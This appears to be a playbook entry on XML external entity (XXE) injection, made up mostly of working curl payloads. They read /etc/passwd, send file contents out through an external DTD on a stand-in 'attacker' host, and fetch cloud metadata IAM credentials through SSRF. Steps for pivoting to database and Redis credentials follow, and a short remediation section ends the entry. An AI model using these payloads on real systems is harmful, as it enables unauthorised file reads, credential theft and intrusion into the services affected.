---
title: XXE External Entity Injection (File Read / SSRF / OOB)
cve: None (implementation flaw)
severity: high
cvss: 8.2
product: Any endpoint that parses XML (SOAP, DOCX/SVG upload, SAML)
versions: Any
ports: 80, 443
keywords: xxe, xml, external entity, file read, oob, saml
entry: Endpoints with Content-Type: application/xml
verified: false
sources: Compiled from public sources (implementation flaw category)
---

## Fingerprinting

- Endpoint accepts XML (`Content-Type: application/xml` or `text/xml`);
- Server parses uploaded DOCX/XLSX/SVG (conversion, preview).

## Prerequisites

- Target uses an XML parser with default configuration (DTD/external entities not disabled).

## PoC

```bash
# 1) Basic: read /etc/passwd
curl -s -X POST 'https://target/api/import' -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r><name>&x;</name></r>
XML
# Verdict: root:x:0:0 echoed back = hit
```

```bash
# 2) OOB exfiltration when there is no echo (parameter entity + external DTD)
# Host evil.dtd on the attacker server:
#   <!ENTITY % f SYSTEM "file:///etc/passwd">
#   <!ENTITY % p "<!ENTITY send SYSTEM 'http://attacker/?d=%f;'>">
cat > /tmp/xxe.xml <<'XML'
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % d SYSTEM "http://attacker/evil.dtd"> %d;]>
<r>&send;</r>
XML
curl -s -X POST 'https://target/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/xxe.xml
# Verdict: attacker receives a request containing the content = hit
```

```bash
# 3) SSRF variant: read cloud metadata
# <!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```

## Exploitation Steps

1. First locate XML entry points (API/upload/SAML);
2. Prefer in-band echo; if none, use OOB (external DTD);
3. After reading configs, pivot to database/Redis credentials;
4. Evidence: response fragment or attacker-side logs.

## Remediation and Mitigation

- Disable DTD and external entities in the parser (`disallow-doctype-decl=true`);
- Parse uploaded DOCX/SVG with a hardened parsing library and enforce size limits.

## References

- OWASP XXE Prevention Cheat Sheet; CWE-611.
